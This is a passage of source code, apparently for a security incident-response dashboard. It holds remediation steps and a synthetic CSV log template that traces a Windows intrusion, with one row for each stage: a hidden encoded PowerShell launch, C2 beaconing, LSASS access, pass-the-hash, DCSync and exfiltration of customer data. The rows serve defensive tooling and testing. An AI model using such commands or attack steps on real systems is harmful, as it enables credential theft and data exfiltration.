    { step: 1, action: "Host Isolation", description: "Maintain network isolation on PC-01, PC-02, and SERVER-01 pending full bit-stream forensic imaging." },
    { step: 2, action: "Credential Revocation", description: "Immediately reset KRBTGT master password (dual-rotation) and cycle all enterprise domain admin credentials." },
    { step: 3, action: "LAPS Deployment", description: "Enforce Microsoft Local Administrator Password Solution across all workstation endpoints to eliminate NTLM pass-the-hash vectors." },
    { step: 4, action: "Database Network Segmentation", description: "Enforce strict zero-trust egress rules preventing DATABASE-PROD from initiating any outbound TCP connection outside VLAN 30." }
  ]
};

// Sample CSV log template rows for the Upload Logs feature
export const SAMPLE_LOG_CSV_TEMPLATE = `timestamp,source_ip,dest_ip,source_port,dest_port,protocol,event_type,severity,asset_id,user,action,details
2026-10-11T01:14:02Z,10.0.1.15,198.51.100.45,51230,443,HTTPS,Process_Create,CRITICAL,PC-01,jdoe,EXECUTE,powershell.exe -w hidden -e aQBlAHgA...
2026-10-11T01:16:35Z,10.0.1.15,198.51.100.45,51234,443,HTTPS,Network_Beacon,HIGH,PC-01,jdoe,ALLOW,Persistent C2 beacon observed
2026-10-11T01:29:10Z,10.0.1.15,10.0.1.15,0,0,LOCAL,LSASS_Access,CRITICAL,PC-01,SYSTEM,SUSPICIOUS,svchost_fake accessed lsass memory
2026-10-11T01:38:40Z,10.0.1.15,10.0.1.28,52184,445,SMB,Logon_Type_3,HIGH,PC-02,Administrator,AUTHENTICATE,NTLM Pass-the-Hash from PC-01
2026-10-11T02:05:12Z,10.0.1.28,10.0.2.5,5985,5985,WinRM,Remote_Exec,CRITICAL,SERVER-01,svc_backup,ELEVATE,wmic remote process creation
2026-10-11T02:18:04Z,10.0.2.5,10.0.2.5,0,0,RPC,DCSync_Query,CRITICAL,SERVER-01,SYSTEM,EXPLOIT,Replication DS-Get-Changes request
2026-10-11T02:22:30Z,10.0.2.5,10.0.3.100,54100,1433,TDS,DB_Bulk_Select,HIGH,DATABASE,db_owner,QUERY,SELECT * FROM customer_pii
2026-10-11T02:33:45Z,10.0.3.100,198.51.100.45,49812,443,TLS,Data_Exfiltration,CRITICAL,DATABASE,postgres,BURST_SEND,4.8GB outbound burst`;
